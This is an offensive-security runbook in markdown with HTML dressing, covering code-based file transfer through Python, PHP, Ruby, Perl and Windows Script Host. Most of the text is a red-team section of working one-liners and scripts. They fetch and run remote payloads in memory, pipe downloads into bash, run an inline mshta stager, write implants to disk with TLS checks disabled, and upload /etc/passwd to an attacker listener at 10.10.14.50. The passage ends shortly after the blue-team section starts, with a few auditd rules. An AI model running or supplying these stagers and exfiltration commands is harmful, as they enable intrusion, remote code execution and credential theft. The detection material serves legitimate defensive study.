---
title: "Programmatic Infiltration & Egress: Transferring Files with Code"
aliases:
  - "Transferring Files with Code"
  - "Language Interpreter File Transfer"
  - "Living-off-the-Land Script Stagers"
  - "WSH & Runtime Payload Ingestion"
tags:
  - offensive-security/code-transfer
  - red-team/lolbins-interpreters
  - evasion/wsh-activex
  - evasion/fileless-code-injection
  - blue-team/interpreter-telemetry
  - blue-team/amsi-wsh-hunting
  - purple-team/atomic-tests
  - mitre/t1059
  - mitre/t1105
  - mitre/t1048
color: "#b026ff"
icon: "⚡"
flame: "neon-plasma-purple"
date_created: 2026-11-05
last_modified: 2026-11-05
status: Master Operations & Defense Runbook
classification: RESTRICTED // RED_TEAM_LEAD // BLUE_SOC
summary: "Comprehensive dual-lens runbook analyzing programmatic file transfer and payload staging via ubiquitous runtimes (Python 2/3, PHP, Ruby, Perl), Windows Script Host (cscript/wscript, JScript, VBScript), fileless memory pipes, standard-library socket exfiltration, Sysmon/Auditd telemetry, and production Sigma rules."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(176, 38, 255, 0.2); padding-bottom: 6px;">
  <div>
    [[Cyber Command Deck|The Codex]] / [[Offensive Security/Offensive Security|01 - Offensive Security]] / <span style="color: #b026ff; font-weight: bold;">Transferring Files with Code</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #b026ff; font-weight: 700;">[RUNTIME: POLYGLOT_ENGINE]</span>
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: LOTL_STAGERS]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: AMSI_WSH_AUDIT]</span>
    <span style="color: #00ff66; font-weight: 700;">[SYSTEM: CROSS_PLATFORM]</span>
  </div>
</div>

<!-- MISSION HUD HEADER: AETHER LIQUID-HOLO COMPILER MATRIX -->
<div class="holo-glass-container" style="border-top: 3px solid #b026ff; background: linear-gradient(135deg, rgba(20, 8, 35, 0.82) 0%, rgba(6, 12, 24, 0.88) 100%); margin-bottom: 22px;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 10px;">
    <span class="holo-badge holo-badge-purple">⚡ PROTOCOL: RUNTIME_CODE_TRANSFER // v7.2</span>
    <span class="holo-badge holo-badge-cyan">CLEARANCE: RED_TEAM_LEAD // BLUE_SOC_LEAD</span>
  </div>
  
  <h1 style="margin: 0 0 8px 0; font-size: 26px; font-weight: 800; letter-spacing: 1px; color: #ffffff; text-shadow: 0 0 20px rgba(176, 38, 255, 0.6);">
    PROGRAMMATIC <span style="color: #b026ff;">FILE INFILTRATION</span> &amp; <span style="color: #00f0ff;">CODE-BASED EGRESS</span>
  </h1>
  
  <div style="color: #a5c5dc; font-size: 13px; line-height: 1.6;">
    Dual-lens operational doctrine analyzing living-off-the-land script interpreter exploitation (Python 2/3, PHP, Ruby, Perl), Windows Script Host binary orchestration (<code>cscript.exe</code>, <code>wscript.exe</code>, <code>mshta.exe</code> with JScript &amp; VBScript COM streams), memory-only pipe evaluation, and zero-dependency socket uploads on the offensive axis, matched with deep endpoint telemetry, AMSI tracking, 5 production Sigma detection rules, and an 8-point Atomic Red Team matrix on the defensive axis.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">RUNTIMES CATALOGED: <strong style="color: #b026ff;">PYTHON 2/3, PHP, RUBY, PERL, WSH, JS, VBS</strong></div>
    <div class="mission-metric">EVASION PROFILE: <strong style="color: #00ff66;">FILELESS MEMORY PIPES &amp; ZERO-DISK STAGING</strong></div>
    <div class="mission-metric">TELEMETRY SENSORS: <strong style="color: #00f0ff;">SYSMON 1 &amp; 3 // AUDITD // AMSI COM TRACE</strong></div>
  </div>
</div>

<!-- DUAL-LENS TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">One-liner language stagers, memory stream execution, WSH ActiveX HTTP retrieval, zero-dependency socket uploads, and AV/AMSI bypass mechanics.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE &amp; PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">Auditd syscall monitoring, Sysmon EID 1/3 network-interpreter correlation, AMSI COM script tracing, 5 Sigma rules, and 8 Atomic tests.</div>
  </div>
</div>

---

## 🎯 Field Engagement Context: Polyglot Blind Egress in Hardened Environments

> [!incident] Red Team Operational Briefing & Threat Context
> **The Threat Environment:** During an advanced adversary simulation against an enterprise financial enclave, all standard transfer utilities (`curl.exe`, `wget`, `powershell.exe`, `bitsadmin.exe`, `certutil.exe`) were locked down by strict AppLocker path rules and endpoint execution policies. Outbound interactive traffic was aggressively monitored by a perimeter next-gen firewall (NGFW).
> 
> **The Polyglot Pivot:** However, the target staging hosts (serving DevOps CI/CD runners, internal web tiers, and legacy administration servers) maintained developer language environments. By weaponizing built-in programming language interpreters—**Python 3**, **PHP CLI**, **Ruby**, **Perl**, and the native Windows Script Host engine (**`cscript.exe`**)—the team bypassed perimeter command filters, staged memory-only secondary implants, and exfiltrated sensitive database dumps without dropping executable binaries to disk.

<!-- NON-MERMAID RUNTIME EXECUTION PIPELINE -->
<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-step" style="border-left: 3px solid #b026ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 01 // RUNTIME DISCOVERY</div>
    <div style="font-weight: 700; color: #b026ff; margin-top: 4px;">Interpreter Fingerprinting</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• <code>which python3 php ruby perl</code><br>• Probe <code>cscript.exe</code> &amp; WSH availability</div>
  </div>
  <div class="pipeline-arrow" style="color: #b026ff; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00f0ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 02 // HTTP/S RETRIEVAL</div>
    <div style="font-weight: 700; color: #00f0ff; margin-top: 4px;">Stream / Socket Ingestion</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• <code>urllib.request / file_get_contents</code><br>• Native ActiveX <code>WinHttp.WinHttpRequest</code></div>
  </div>
  <div class="pipeline-arrow" style="color: #00f0ff; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ffd166;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 03 // DISKLESS STAGING</div>
    <div style="font-weight: 700; color: #ffd166; margin-top: 4px;">Fileless Execution Pipe</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Stream payload straight to <code>bash</code><br>• Memory <code>eval()</code> / <code>exec()</code> compilation</div>
  </div>
  <div class="pipeline-arrow" style="color: #00ff66; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00ff66;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 04 // PERSISTENCE / C2</div>
    <div style="font-weight: 700; color: #00ff66; margin-top: 4px;">C2 Implant Detonation</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• LinEnum / PowerView live in memory<br>• Zero-file footprint on host disk</div>
  </div>
</div>

---

## 📊 Cross-Runtime Capability & Evasion Decision Matrix

<!-- FROSTED DECISION MATRIX -->
<div class="decision-matrix" style="margin: 20px 0; overflow-x: auto;">
  <table style="width: 100%; border-collapse: collapse; font-size: 12px; background: rgba(7, 11, 18, 0.7); backdrop-filter: blur(14px); border: 1px solid rgba(176, 38, 255, 0.25); border-radius: 6px;">
    <thead>
      <tr style="border-bottom: 2px solid rgba(176, 38, 255, 0.4); background: rgba(176, 38, 255, 0.08); font-family: var(--font-monospace); color: #00f0ff;">
        <th style="padding: 10px; text-align: left;">Runtime Environment</th>
        <th style="padding: 10px; text-align: left;">Target OS Ubiquity</th>
        <th style="padding: 10px; text-align: left;">One-Liner Flag</th>
        <th style="padding: 10px; text-align: left;">Core Ingress Module</th>
        <th style="padding: 10px; text-align: center;">Fileless Pipe</th>
        <th style="padding: 10px; text-align: center;">Stealth / Evasion Profile</th>
      </tr>
    </thead>
    <tbody>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #ffd700; font-weight: bold;">Python 3.x</td>
        <td style="padding: 10px;">Linux (Default), macOS, Win (Dev)</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>-c</code></td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>urllib.request.urlretrieve()</code></td>
        <td style="padding: 10px; text-align: center; color: #00ff66;">✔ <code>exec(urlopen().read())</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66; font-weight: bold;">High (Memory-Only)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #4d7cfe; font-weight: bold;">Python 2.7 (Legacy)</td>
        <td style="padding: 10px;">RHEL 7, CentOS 6/7, Legacy Win</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>-c</code></td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>urllib.urlretrieve()</code></td>
        <td style="padding: 10px; text-align: center; color: #00ff66;">✔ <code>exec(urllib.urlopen().read())</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffd166; font-weight: bold;">Medium (Auditd Logged)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #b026ff; font-weight: bold;">PHP Core CLI</td>
        <td style="padding: 10px;">77%+ Web Servers, LAMP/LEMP</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>-r</code></td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>file_get_contents() / fopen()</code></td>
        <td style="padding: 10px; text-align: center; color: #00ff66;">✔ <code>@file() | bash</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66; font-weight: bold;">High (Web Shell LOLBin)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">Ruby</td>
        <td style="padding: 10px;">macOS, Linux (Rails), Dev Nodes</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>-e</code></td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>Net::HTTP.get() / open-uri</code></td>
        <td style="padding: 10px; text-align: center; color: #00ff66;">✔ <code>eval(URI.open().read)</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66; font-weight: bold;">High (Unmonitored)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #00e5ff; font-weight: bold;">Perl 5</td>
        <td style="padding: 10px;">Linux (Ubiquitous Core Base)</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>-e</code></td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>LWP::Simple::getstore()</code></td>
        <td style="padding: 10px; text-align: center; color: #00ff66;">✔ <code>eval get("...")</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffd166; font-weight: bold;">Medium (Legacy Noise)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ffb800; font-weight: bold;">JScript (cscript.exe)</td>
        <td style="padding: 10px;">Windows (Native Win98 ➔ Win11)</td>
        <td style="padding: 10px; font-family: var(--font-monospace);">CLI Script</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>WinHttp.WinHttpRequest.5.1</code></td>
        <td style="padding: 10px; text-align: center; color: #ff0055;">✖ (Requires Disk / Mshta)</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffaa00; font-weight: bold;">Medium (AMSI Monitored)</span></td>
      </tr>
      <tr>
        <td style="padding: 10px; color: #00ff66; font-weight: bold;">VBScript (cscript.exe)</td>
        <td style="padding: 10px;">Windows (Default Built-In)</td>
        <td style="padding: 10px; font-family: var(--font-monospace);">CLI Script</td>
        <td style="padding: 10px; font-family: var(--font-monospace);"><code>Microsoft.XMLHTTP / ADODB.Stream</code></td>
        <td style="padding: 10px; text-align: center; color: #ff0055;">✖ (Requires Disk / Mshta)</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffaa00; font-weight: bold;">Medium (WSH Monitored)</span></td>
      </tr>
    </tbody>
  </table>
</div>

---

# 🔴 SECTION 01: RED TEAM TACTICAL CODE INGESTION & EXFILTRATION

<div class="red-team-section">

<div class="hud-grid" style="margin: 18px 0;">
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">CROSS-PLATFORM LOTL</div>
    <div class="hud-value" style="color: #ff0055; font-size: 13px;">PYTHON &amp; PHP CLI</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">One-Liner Ingestion &amp; Memory Stream</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">LEGACY NATIVE CORE</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 13px;">RUBY &amp; PERL</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Minimalist Socket &amp; HTTP Transport</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #b026ff;">
    <div class="hud-label">WINDOWS SCRIPT HOST</div>
    <div class="hud-value" style="color: #b026ff; font-size: 13px;">CSCRIPT / WSCRIPT</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">JScript &amp; VBScript ActiveX Primitives</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">EXFILTRATION RADAR</div>
    <div class="hud-value" style="color: #00ff66; font-size: 13px;">MULTIPART POST</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Zero-Dependency HTTP Loot Exfiltration</div>
  </div>
</div>

---

## 🐍 Python 2 &amp; Python 3 Programmatic Ingestion Tradecraft

Python is omnipresent across modern Linux distributions, cloud workloads, and enterprise developer workstations. The `-c` flag allows adversaries to execute inline execution blocks without writing `.py` script files to the target storage subsystem.

### 1. Python 3 Modern Tool Ingress (`urllib.request`)

In Python 3 environments, `urllib.request.urlretrieve` directly downloads remote assets to target filesystem destinations:

> [!red-team] PYTHON_3_INGRESS // DIRECT DISK PERSISTENCE
> ```bash
> # Download remote staging script and write directly to disk
> python3 -c 'import urllib.request; urllib.request.urlretrieve("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "LinEnum.sh")'
> ```

> [!red-team] PYTHON_3_STEALTH // CUSTOM USER-AGENT & SSL VERIFICATION BYPASS
> In enterprise environments with strict TLS inspection proxies or custom security certificates, standard `urlretrieve` fails. Red teams utilize low-level request handlers with unverified SSL contexts and custom spoofed User-Agents:
> ```python
> python3 -c '
> import urllib.request, ssl
> ctx = ssl._create_unverified_context()
> req = urllib.request.Request(
>     "https://10.10.14.50/implant.bin",
>     headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
> )
> with urllib.request.urlopen(req, context=ctx) as response, open("/tmp/implant.bin", "wb") as f:
>     f.write(response.read())
> '
> ```

### 2. Python 2 Legacy Tool Ingress (`urllib`)

When operating on older Unix machines, legacy network appliances, or RHEL/CentOS 6/7 instances, Python 2.7 remains the primary interpreter:

> [!red-team] PYTHON_2_INGRESS // LEGACY URLRETRIEVE ONE-LINER
> ```bash
> # Python 2.7 Ingress One-Liner
> python2.7 -c 'import urllib; urllib.urlretrieve("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "LinEnum.sh")'
> ```

### 3. Fileless In-Memory Python Payload Detonation

Writing reconnaissance scripts or compiled payloads to disk triggers endpoint filesystem hooks (`fanotify`, `kprobes`, AV on-access scanners). Red teams bypass disk persistence entirely by reading the remote script directly into Python's interpreter memory space using `exec()`:

> [!red-team] PYTHON_FILELESS // MEMORY-ONLY SCRIPT EVALUATION
> ```bash
> # Read directly from remote HTTP server and compile in-memory (Zero Disk Artifacts)
> python3 -c 'import urllib.request; exec(urllib.request.urlopen("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh").read().decode("utf-8"))'
> ```

---

## 🐘 PHP Core Ingestion &amp; Streaming Bash Execution Pipes

PHP is deployed across over 77% of public-facing web servers. When red teams gain code execution through a web vulnerability (e.g. Remote Code Execution, command injection, or an uploaded web shell), PHP's rich file and stream-handling modules offer diverse download vectors.

### 1. PHP Standard Ingestion via `file_get_contents()` &amp; `file_put_contents()`

The `-r` CLI flag instructs the PHP binary to run code directly without requiring script tags (`<?php ... ?>`):

> [!red-team] PHP_INGRESS // BUFFERED GET/PUT COMBINATION
> ```bash
> # Fetch remote payload and commit to local directory
> php -r '$file = file_get_contents("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh"); file_put_contents("LinEnum.sh", $file);'
> ```

### 2. Stream-Chunked File Ingress via `fopen()` Buffer Optimization

For large payloads (e.g., full C2 binaries, memory dumpers, or tools exceeding standard PHP memory limits like `memory_limit = 128M`), buffering the payload in 1024-byte chunks prevents interpreter memory exhaustion:

> [!red-team] PHP_STREAM // CHUNKED MEMORY-SAFE DOWNLOADER
> ```bash
> # Low-overhead stream chunking via fopen() handles arbitrarily large binaries
> php -r '
> const BUFFER = 1024;
> $fremote = fopen("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "rb");
> $flocal  = fopen("LinEnum.sh", "wb");
> while ($buffer = fread($fremote, BUFFER)) {
>     fwrite($flocal, $buffer);
> }
> fclose($flocal);
> fclose($fremote);'
> ```

### 3. Fileless PHP Pipe Straight to Shell (`@file()` ➔ `bash`)

Adversaries leverage PHP's URL fopen wrappers to stream remote shell scripts line-by-line directly through an inter-process pipe into `/bin/bash`:

> [!red-team] PHP_FILELESS_PIPE // STREAMING SCRIPT TO BASH
> ```bash
> # Stream remote bash script directly into the stdin of bash
> php -r '$lines = @file("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh"); foreach ($lines as $line) { echo $line; }' | bash
> ```

> [!tip] OpSec Technique: In-Memory PHP Payload Eval
> If targeting a PHP web application environment where `/bin/bash` or `sh` is restricted or monitored by host-based sandboxes, execute raw PHP payloads in-memory via `eval()`:
> ```bash
> php -r 'eval(file_get_contents("http://10.10.14.50/payload.php.txt"));'
> ```

---

## 💎 Ruby &amp; 🐪 Perl Minimalist LOTL Ingress

In stripped Linux systems or custom developer appliances where Python and PHP have been uninstalled or isolated, Ruby and Perl serve as ubiquitous fallback interpreters.

### 1. Ruby HTTP Retrieval Tradecraft (`Net::HTTP` &amp; `open-uri`)

The `-e` switch executes inline Ruby code. Ruby provides modular HTTP libraries capable of high-speed binary staging:

> [!red-team] RUBY_INGRESS // NET::HTTP ONE-LINER
> ```bash
> # Ruby Net::HTTP direct file persistence
> ruby -e 'require "net/http"; File.write("LinEnum.sh", Net::HTTP.get(URI.parse("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh")))'
> ```

> [!red-team] RUBY_FILELESS // IN-MEMORY EVAL VIA OPEN-URI
> ```bash
> # Stream script directly into Ruby runtime memory space
> ruby -e 'require "open-uri"; eval(URI.open("http://10.10.14.50/stager.rb").read)'
> ```

### 2. Perl Network Staging (`LWP::Simple` &amp; Raw Sockets)

Perl is deeply embedded into the base distributions of Debian, Ubuntu, Red Hat, and SUSE:

> [!red-team] PERL_INGRESS // LWP::SIMPLE GETSTORE
> ```bash
> # Perl LWP module download and disk store
> perl -e 'use LWP::Simple; getstore("https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh", "LinEnum.sh");'
> ```

> [!red-team] PERL_SOCKET // ZERO-DEPENDENCY RAW TCP SOCKET INGRESS
> When high-level CPAN modules (`LWP::Simple`, `HTTP::Tiny`) are missing, Perl's native core `IO::Socket::INET` module provides raw HTTP streaming:
> ```bash
> perl -e '
> use IO::Socket::INET;
> my $sock = IO::Socket::INET->new(PeerAddr => "10.10.14.50", PeerPort => 8000, Proto => "tcp") or die "ERR";
> print $sock "GET /implant.elf HTTP/1.0\r\nHost: 10.10.14.50\r\n\r\n";
> open(my $fh, ">", "/tmp/implant.elf");
> binmode $fh;
> my $header_done = 0;
> while (<$sock>) {
>     if (!$header_done) { if ($_ =~ /^\r?\n$/) { $header_done = 1; } next; }
>     print $fh $_;
> }
> close($fh); close($sock);
> chmod 0755, "/tmp/implant.elf";
> '
> ```

---

## 🪟 Windows Script Host (WSH): JScript &amp; VBScript Infiltration

Windows Script Host (`cscript.exe` and `wscript.exe`) has been installed by default on every Microsoft Windows operating system since Windows 98. Because WSH executes signed Microsoft binaries located in `C:\Windows\System32`, it represents one of the most reliable **Living-off-the-Land Binaries (LOLBins)** for bypassing perimeter file transfer restrictions.

### 1. JScript File Download via `WinHttp.WinHttpRequest.5.1` &amp; `ADODB.Stream`

JScript scripts can leverage COM objects natively exposed in the Windows operating system. The `WinHttp.WinHttpRequest.5.1` object performs HTTP/HTTPS communication, and the `ADODB.Stream` COM object writes raw binary streams to disk without binary corruption:

> [!red-team] JSCRIPT_STAGER // WGET.JS ENGINE SPECIFICATION
> ```javascript
> // wget.js - Tactical JScript Ingress Engine
> var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
> WinHttpReq.Open("GET", WScript.Arguments(0), /*async=*/false);
> WinHttpReq.Send();
> 
> var BinStream = new ActiveXObject("ADODB.Stream");
> BinStream.Type = 1; // 1 = adTypeBinary
> BinStream.Open();
> BinStream.Write(WinHttpReq.ResponseBody);
> BinStream.SaveToFile(WScript.Arguments(1), 2); // 2 = adSaveCreateOverWrite
> BinStream.Close();
> ```

> [!red-team] CSCRIPT_JSCRIPT // TERMINAL EXECUTION TRIGGER
> ```cmd
> :: Execute JScript download using cscript.exe (No GUI popups)
> C:\htb> cscript.exe /nologo wget.js https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1 PowerView.ps1
> ```

### 2. VBScript File Ingress via `Microsoft.XMLHTTP` &amp; `ADODB.Stream`

Similarly, VBScript instantiates `Microsoft.XMLHTTP` to issue an unauthenticated GET request and streams the response bytes to disk:

> [!red-team] VBSCRIPT_STAGER // WGET.VBS ENGINE SPECIFICATION
> ```vbscript
> ' wget.vbs - Tactical VBScript Ingress Engine
> Dim xHttp: Set xHttp = CreateObject("Microsoft.XMLHTTP")
> Dim bStrm: Set bStrm = CreateObject("Adodb.Stream")
> 
> xHttp.Open "GET", WScript.Arguments.Item(0), False
> xHttp.Send
> 
> With bStrm
>     .Type = 1 ' adTypeBinary
>     .Open
>     .Write xHttp.responseBody
>     .SaveToFile WScript.Arguments.Item(1), 2 ' Overwrite existing
>     .Close
> End With
> ```

> [!red-team] CSCRIPT_VBSCRIPT // TERMINAL EXECUTION TRIGGER
> ```cmd
> :: Execute VBScript download using cscript.exe
> C:\htb> cscript.exe /nologo wget.vbs https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1 PowerView2.ps1
> ```

### 3. Diskless WSH Execution: Inline JScript via `mshta.exe` &amp; `rundll32.exe`

Rather than writing `.js` or `.vbs` files to disk (which creates forensic traces in `MFT` and `USN Journal`), red teams invoke JScript code inline via LOLBins:

> [!red-team] MSHTA_INLINE // DISKLESS JSCRIPT STAGER
> ```cmd
> :: Execute JScript inline without creating a .js file on disk
> mshta.exe javascript:a=new ActiveXObject("WinHttp.WinHttpRequest.5.1");a.Open("GET","http://10.10.14.50/payload.hta",false);a.Send();b=new ActiveXObject("WScript.Shell");b.Run(a.ResponseText,0,false);close();
> ```

---

## 📡 Programmatic Data Exfiltration: Python Multipart Upload Operations

When exfiltrating sensitive credential databases (`/etc/shadow`, `SAM`, `NTDS.dit`) or internal network captures across corporate firewalls, outbound HTTP/HTTPS POST operations blend seamlessly with legitimate web browsing.

### 1. Attacker C2 Infrastructure: Python 3 `uploadserver` Module

The Python `uploadserver` module implements an RFC-compliant HTTP multipart file upload receiver:

> [!red-team] C2_LISTENER // INITIALIZING UPLOADSERVER
> ```bash
> # 1. Install uploadserver on attacker system
> pip3 install uploadserver
> 
> # 2. Start listener on standard HTTP port
> python3 -m uploadserver 8000
> # Output: Serving HTTP on 0.0.0.0 port 8000 (File upload available at /upload)
> ```

### 2. Compromised Host Exfiltration via Python 3 `requests` Module

When the `requests` library is available on the compromised host, exfiltration is achieved with a clean one-liner:

> [!red-team] PYTHON_REQUESTS_UPLOAD // ONE-LINER EXFILTRATION
> ```bash
> python3 -c 'import requests; requests.post("http://10.10.14.50:8000/upload", files={"files": open("/etc/passwd", "rb")})'
> ```

> [!red-team] PYTHON_SCRIPT_BREAKDOWN // MODULAR EXFILTRATION STRUCTURE
> ```python
> #!/usr/bin/env python3
> import requests
> 
> # Target listener upload endpoint
> URL = "http://10.10.14.50:8000/upload"
> 
> # Open binary file handle for target sensitive artifact
> with open("/etc/passwd", "rb") as target_file:
>     # Issue HTTP multipart POST
>     response = requests.post(URL, files={"files": target_file})
>     print(f"[*] Exfiltration Status: {response.status_code}")
> ```

### 3. Elite OpSec: Zero-Dependency Python Exfiltration (`urllib.request`)

In locked-down production servers, the third-party `requests` library is almost never installed. Red teams must rely strictly on Python's **Standard Library** to construct raw multipart/form-data payloads:

> [!red-team] ZERO_DEPENDENCY_UPLOAD // PYTHON STANDARD LIBRARY ONLY
> ```bash
> python3 -c '
> import urllib.request, uuid
> boundary = uuid.uuid4().hex
> filename = "/etc/passwd"
> with open(filename, "rb") as f:
>     content = f.read()
> data = (
>     f"--{boundary}\r\n"
>     f"Content-Disposition: form-data; name=\"files\"; filename=\"passwd\"\r\n"
>     f"Content-Type: application/octet-stream\r\n\r\n"
> ).encode() + content + f"\r\n--{boundary}--\r\n".encode()
> req = urllib.request.Request(
>     "http://10.10.14.50:8000/upload",
>     data=data,
>     headers={"Content-Type": f"multipart/form-data; boundary={boundary}"}
> )
> res = urllib.request.urlopen(req)
> print(f"[+] Loot Exfiltrated: {res.status}")
> '
> ```

</div>

---

# 🔵 SECTION 02: BLUE TEAM DETECTION & PURPLE TEAM DEFENSE MATRIX

<div class="blue-team-section">

<div class="hud-grid" style="margin: 20px 0;">
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">PROCESS ANOMALY TELEMETRY</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 12px;">SYSMON EID 1 &amp; EID 4688</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Detects CLI flags <code>-c</code>, <code>-r</code>, <code>-e</code>, and WSH execution</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">NETWORK-PROCESS CORRELATION</div>
    <div class="hud-value" style="color: #ff0055; font-size: 12px;">SYSMON EVENT ID 3</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Outbound sockets from non-browser interpreters</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #b026ff;">
    <div class="hud-label">SCRIPT ENGINE CONFINEMENT</div>
    <div class="hud-value" style="color: #b026ff; font-size: 12px;">AMSI &amp; WSH POLICIES</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Blocks COM <code>WinHttp</code> and disables <code>cscript.exe</code></div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">KERNEL AUDITING</div>
    <div class="hud-value" style="color: #00ff66; font-size: 12px;">AUDITD SYSCALLS</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Traces <code>connect</code> and <code>execve</code> on language runtimes</div>
  </div>
</div>

---

## 🔍 Process Creation, Interpreter Lineage &amp; Script Block Telemetry

Adversaries executing code-based file transfers generate distinctive anomalies across process creation and network telemetry. Unlike compiled applications, language interpreters require command-line arguments (e.g. `python -c`, `php -r`) or script paths (e.g. `cscript.exe wget.js`) that expose their operational intent.

### 1. Linux Auditd Rules for Language Interpreter Sockets

To capture language interpreters initiating unauthorized network sockets or spawning child shells, deploy targeted syscall rules in `/etc/audit/rules.d/interpreter-transfer.rules`:

> [!blue-team] AUDITD_RULES // INTERPRETER EXECUTION & SOCKET TRACE
> ```bash
> # Track execution of language interpreters with full command-line arguments
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/python3 -k T1059_python_exec
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/php -k T1059_php_exec
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/ruby -k T1059_ruby_exec
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/perl -k T1059_perl_exec
> 
> # Track network connect syscalls initiated by interpreters
> -a always,exit -F arch=b64 -S connect -F exe=/usr/bin/python3 -k T1105_python_network
> -a always,exit -F arch=b64 -S connect -F exe=/usr/bin/php -k T1105_php_network
> ```

